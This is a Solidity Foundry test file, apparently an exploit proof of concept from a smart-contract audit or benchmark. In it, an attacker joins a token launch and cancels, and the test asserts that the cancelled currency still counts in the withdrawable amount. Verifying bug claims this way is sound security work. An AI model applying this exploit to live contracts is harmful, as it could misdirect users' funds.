// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_524_L09_r1 is ExhibitHarness {
    bytes32 internal constant ATTACKER_PART_ID = keccak256("attackerPart");
    bytes32 internal constant ATTACKER_USER_ID = keccak256("attackerUser");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupLaunchGroup();

        address attacker = user2;
        _victim(user1);
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));

        _victimParticipate();
        _attackerParticipateAndCancel();

        // Claimed bug: cancelled attacker's currency remains counted in withdrawable amount.
        uint256 withdrawable = launch.getWithdrawableAmountByCurrency(address(currency));
        assertEq(withdrawable, 2000 * 10 ** launch.tokenDecimals(), "stale withdrawable accounting not present");
    }

    function _victimParticipate() private {
        ParticipationRequest memory req = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), 1000 * 10 ** launch.tokenDecimals());
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _attackerParticipateAndCancel() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: ATTACKER_PART_ID,
            userId: ATTACKER_USER_ID,
            userAddress: user2,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(user2);
        currency.approve(address(launch), 1000 * 10 ** launch.tokenDecimals());
        launch.participate(req, sig);
        vm.stopPrank();

        CancelParticipationRequest memory creq = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: ATTACKER_PART_ID,
            userId: ATTACKER_USER_ID,
            userAddress: user2,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory csig = _signRequest(abi.encode(creq));

        vm.prank(user2);
        launch.cancelParticipation(creq, csig);
    }
}
